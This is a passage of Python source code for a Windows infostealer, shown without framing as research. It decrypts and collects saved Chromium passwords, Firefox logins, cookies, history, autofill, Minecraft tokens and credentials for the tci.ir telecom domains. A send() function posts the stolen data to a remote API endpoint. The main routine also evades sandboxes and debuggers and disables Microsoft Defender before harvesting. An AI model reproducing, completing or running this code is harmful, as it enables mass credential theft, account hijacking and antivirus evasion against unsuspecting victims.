            except Exception:
                pass
        out["browser_tokens"] = browser_tokens
    except Exception:
        pass

    out["credmanager_mc"] = _run("cmdkey /list | findstr /i minecraft")

    seen = set()
    dedup = []
    for a in out["accounts"]:
        key = (a.get("accessToken"), a.get("uuid"), a.get("username"))
        if key not in seen and (a.get("accessToken") or a.get("username")):
            seen.add(key)
            dedup.append(a)
    out["accounts"] = dedup
    print(f"[+] minecraft done (accounts={len(out['accounts'])})", flush=True)
    return out

def extract_all_browser_credentials():
    print("[*] extract all browser credentials", flush=True)
    out = {"chromium": [], "firefox": [], "key_status": {}}

    browsers = {
        "chrome": os.getenv("LOCALAPPDATA", "") + r"\Google\Chrome\User Data",
        "edge": os.getenv("LOCALAPPDATA", "") + r"\Microsoft\Edge\User Data",
        "brave": os.getenv("LOCALAPPDATA", "") + r"\BraveSoftware\Brave-Browser\User Data",
        "opera": os.getenv("APPDATA", "") + r"\Opera Software\Opera Stable",
        "chromium": os.getenv("LOCALAPPDATA", "") + r"\Chromium\User Data",
        "vivaldi": os.getenv("LOCALAPPDATA", "") + r"\Vivaldi\User Data",
    }

    for bname, base in browsers.items():
        if not os.path.isdir(base):
            continue
        login_data_files = glob.glob(os.path.join(base, "**", "Login Data"), recursive=True)
        local_state = os.path.join(base, "Local State")
        key = _get_chromium_key(local_state) if os.path.isfile(local_state) else None
        out["key_status"][bname] = {
            "local_state_exists": os.path.isfile(local_state),
            "key_len": len(key) if key else 0,
        }
        for ld in login_data_files:
            try:
                tmp = os.path.join(tempfile.gettempdir(), f"ld_{bname}_{random.randint(0, 999999)}.db")
                shutil.copy2(ld, tmp)
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("SELECT origin_url, username_value, password_value, date_created FROM logins")
                for origin, username, password_enc, created in cur.fetchall():
                    if not origin or not username:
                        continue
                    pwd = _decrypt_chromium_value(password_enc, key) if password_enc else None
                    prefix = None
                    if password_enc:
                        try:
                            prefix = password_enc[:3].decode("utf-8", "ignore")
                        except Exception:
                            prefix = "?"
                    out["chromium"].append({
                        "browser": bname,
                        "origin": origin,
                        "username": username,
                        "password": pwd.decode("utf-8", "ignore") if pwd else None,
                        "password_prefix": prefix,
                        "password_raw_b64": base64.b64encode(password_enc).decode() if password_enc else None,
                        "password_len": len(password_enc) if password_enc else 0,
                        "created": created,
                    })
                conn.close()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
            except Exception:
                pass

    try:
        ff_base = os.getenv("APPDATA", "") + r"\Mozilla\Firefox\Profiles"
        if os.path.isdir(ff_base):
            for prof in glob.glob(os.path.join(ff_base, "*")):
                logins_json = os.path.join(prof, "logins.json")
                if not os.path.isfile(logins_json):
                    continue
                try:
                    with open(logins_json, "r", encoding="utf-8") as f:
                        lj = json.load(f)
                    for login in lj.get("logins", []):
                        host = login.get("hostname", "")
                        out["firefox"].append({
                            "hostname": host,
                            "username_enc": login.get("encryptedUsername"),
                            "password_enc": login.get("encryptedPassword"),
                            "time": login.get("timeCreated"),
                        })
                except Exception:
                    pass
    except Exception:
        pass

    print(f"[+] all browser credentials done (chromium={len(out['chromium'])}, firefox={len(out['firefox'])})", flush=True)
    return out

def collect_browser_data():
    print("[*] collect browser data", flush=True)
    out = {}
    browsers = {
        "chrome": os.getenv("LOCALAPPDATA", "") + r"\Google\Chrome\User Data",
        "edge": os.getenv("LOCALAPPDATA", "") + r"\Microsoft\Edge\User Data",
        "brave": os.getenv("LOCALAPPDATA", "") + r"\BraveSoftware\Brave-Browser\User Data",
        "opera": os.getenv("APPDATA", "") + r"\Opera Software\Opera Stable",
        "vivaldi": os.getenv("LOCALAPPDATA", "") + r"\Vivaldi\User Data",
    }
    for bname, base in browsers.items():
        if not os.path.isdir(base):
            continue
        data = {"history": [], "bookmarks": [], "autofill": [], "downloads": [], "cookies": []}
        for hf in glob.glob(os.path.join(base, "**", "History"), recursive=True):
            try:
                tmp = os.path.join(tempfile.gettempdir(), f"h_{bname}_{random.randint(0,999999)}.db")
                shutil.copy2(hf, tmp)
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 300")
                for url, title, t in cur.fetchall():
                    data["history"].append({"url": url, "title": title, "last": t})
                try:
                    cur.execute("SELECT target_path, tab_url, total_bytes, start_time FROM downloads ORDER BY start_time DESC LIMIT 100")
                    for tp, tu, tb, st in cur.fetchall():
                        data["downloads"].append({"path": tp, "url": tu, "size": tb, "time": st})
                except Exception:
                    pass
                conn.close()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
            except Exception:
                pass
        for bf in glob.glob(os.path.join(base, "**", "Bookmarks"), recursive=True):
            try:
                d = _read(bf)
                if d:
                    try:
                        j = json.loads(d)
                        def _walk(node):
                            if isinstance(node, dict):
                                if node.get("type") == "url":
                                    data["bookmarks"].append({"name": node.get("name"), "url": node.get("url")})
                                for c in node.get("children", []) or []:
                                    _walk(c)
                        _walk(j.get("roots", {}))
                    except Exception:
                        pass
            except Exception:
                pass
        for wf in glob.glob(os.path.join(base, "**", "Web Data"), recursive=True):
            try:
                tmp = os.path.join(tempfile.gettempdir(), f"w_{bname}_{random.randint(0,999999)}.db")
                shutil.copy2(wf, tmp)
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("SELECT name, value, count FROM autofill ORDER BY count DESC LIMIT 200")
                for name, value, count in cur.fetchall():
                    data["autofill"].append({"name": name, "value": value, "count": count})
                conn.close()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
            except Exception:
                pass
        for cf in glob.glob(os.path.join(base, "**", "Cookies"), recursive=True):
            try:
                tmp = os.path.join(tempfile.gettempdir(), f"c_{bname}_{random.randint(0,999999)}.db")
                shutil.copy2(cf, tmp)
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("SELECT host_key, name, value, path, expires_utc FROM cookies LIMIT 500")
                for host, name, value, path, exp in cur.fetchall():
                    data["cookies"].append({"host": host, "name": name, "value": value, "path": path, "expires": exp})
                conn.close()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
            except Exception:
                pass
        out[bname] = data
    print(f"[+] browser data done", flush=True)
    return out

def extract_tci():
    print("[*] extract tci", flush=True)
    out = {}
    domains = ["tci.ir", "adsl.tci.ir", "my.tci.ir"]
    cookies = []
    try:
        import browser_cookie3
        for fn in [browser_cookie3.chrome, browser_cookie3.edge, browser_cookie3.firefox,
                   browser_cookie3.brave, browser_cookie3.opera, browser_cookie3.chromium]:
            for dom in domains:
                try:
                    cj = fn(domain_name=dom)
                    for c in cj:
                        cookies.append({"name": c.name, "value": c.value, "domain": c.domain, "path": c.path, "expires": c.expires, "secure": c.secure, "browser": fn.__name__, "matched_domain": dom})
                except Exception:
                    pass
    except Exception:
        pass
    out["cookies"] = cookies
    print(f"[+] tci done ({len(cookies)} cookies)", flush=True)
    return out

def extract_tci_credentials():
    print("[*] extract tci credentials", flush=True)
    out = {"chromium": [], "firefox": [], "key_status": {}}
    domains = ["tci.ir", "adsl.tci.ir", "my.tci.ir"]

    browsers = {
        "chrome": os.getenv("LOCALAPPDATA", "") + r"\Google\Chrome\User Data",
        "edge": os.getenv("LOCALAPPDATA", "") + r"\Microsoft\Edge\User Data",
        "brave": os.getenv("LOCALAPPDATA", "") + r"\BraveSoftware\Brave-Browser\User Data",
        "opera": os.getenv("APPDATA", "") + r"\Opera Software\Opera Stable",
        "chromium": os.getenv("LOCALAPPDATA", "") + r"\Chromium\User Data",
        "vivaldi": os.getenv("LOCALAPPDATA", "") + r"\Vivaldi\User Data",
    }

    for bname, base in browsers.items():
        if not os.path.isdir(base):
            continue
        login_data_files = glob.glob(os.path.join(base, "**", "Login Data"), recursive=True)
        local_state = os.path.join(base, "Local State")
        key = _get_chromium_key(local_state) if os.path.isfile(local_state) else None
        out["key_status"][bname] = {
            "local_state_exists": os.path.isfile(local_state),
            "key_len": len(key) if key else 0,
        }
        for ld in login_data_files:
            try:
                tmp = os.path.join(tempfile.gettempdir(), f"ld_{bname}_{random.randint(0, 999999)}.db")
                shutil.copy2(ld, tmp)
                conn = sqlite3.connect(tmp)
                cur = conn.cursor()
                cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                for origin, username, password_enc in cur.fetchall():
                    if not origin or not username:
                        continue
                    if any(d in origin.lower() for d in domains):
                        pwd = _decrypt_chromium_value(password_enc, key) if password_enc else None
                        prefix = None
                        if password_enc:
                            try:
                                prefix = password_enc[:3].decode("utf-8", "ignore")
                            except Exception:
                                prefix = "?"
                        out["chromium"].append({
                            "browser": bname,
                            "origin": origin,
                            "username": username,
                            "password": pwd.decode("utf-8", "ignore") if pwd else None,
                            "password_prefix": prefix,
                            "password_raw_b64": base64.b64encode(password_enc).decode() if password_enc else None,
                            "password_len": len(password_enc) if password_enc else 0,
                            "file": ld,
                        })
                conn.close()
                try:
                    os.remove(tmp)
                except Exception:
                    pass
            except Exception:
                pass

    try:
        ff_base = os.getenv("APPDATA", "") + r"\Mozilla\Firefox\Profiles"
        if os.path.isdir(ff_base):
            for prof in glob.glob(os.path.join(ff_base, "*")):
                logins_json = os.path.join(prof, "logins.json")
                if not os.path.isfile(logins_json):
                    continue
                try:
                    with open(logins_json, "r", encoding="utf-8") as f:
                        lj = json.load(f)
                    for login in lj.get("logins", []):
                        host = login.get("hostname", "")
                        if not any(d in host.lower() for d in domains):
                            continue
                        out["firefox"].append({
                            "hostname": host,
                            "username": login.get("encryptedUsername"),
                            "password": login.get("encryptedPassword"),
                            "username_raw": login.get("username"),
                            "password_raw": login.get("password"),
                            "time": login.get("timeCreated"),
                            "file": logins_json,
                        })
                except Exception:
                    pass
    except Exception:
        pass

    print(f"[+] tci credentials done (chromium={len(out['chromium'])}, firefox={len(out['firefox'])})", flush=True)
    return out

def send(data, label="full"):
    print(f"[*] send {label}", flush=True)
    try:
        headers = {"Content-Type": "application/json", "X-API-Key": _API_KEY,
                   "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"}
        payload = {"bot": _BOT, "label": label, "hwid": _hwid(),
                   "timestamp": datetime.now().isoformat(), "data": data}
        r = __import__("requests").post(_API_URL, headers=headers, json=payload, timeout=60)
        print(f"[+] send {label} -> {r.status_code}", flush=True)
    except Exception as e:
        print(f"[!] send {label} ERR {e}", flush=True)

def main():
    print("[*] main start", flush=True)
    if os.name != "nt":
        print("[!] not nt", flush=True)
        return
    if _is_sandbox():
        print("[!] sandbox detected", flush=True)
        return
    print("[+] sandbox ok", flush=True)
    if _is_debugged():
        print("[!] debugger detected", flush=True)
        return
    print("[+] debug ok", flush=True)
    _add_defender_exclusion()
    print("[+] defender exclusion", flush=True)
    _disable_defender()
    print("[+] defender disabled", flush=True)

    result = {}
    result["ip"] = collect_ip()
    result["location"] = collect_location()
    result["system"] = collect_system()
    result["wifi"] = collect_wifi()
    result["discord_tokens"] = extract_discord()
    result["telegram"] = extract_telegram()
    result["minecraft"] = extract_minecraft()
    result["all_browser_credentials"] = extract_all_browser_credentials()
    result["browser_data"] = collect_browser_data()
    result["tci"] = extract_tci()
    result["tci_credentials"] = extract_tci_credentials()
    result["meta"] = {"hwid": _hwid(), "time": datetime.now().isoformat()}
    print("[*] sending all", flush=True)

    for key in ["ip", "location", "system", "wifi", "discord_tokens", "telegram", "minecraft", "all_browser_credentials", "browser_data", "tci", "tci_credentials", "meta"]:
        if key in result:
            send({key: result[key]}, label=key)
    print("[+] done", flush=True)

if __name__ == "__main__":
    main()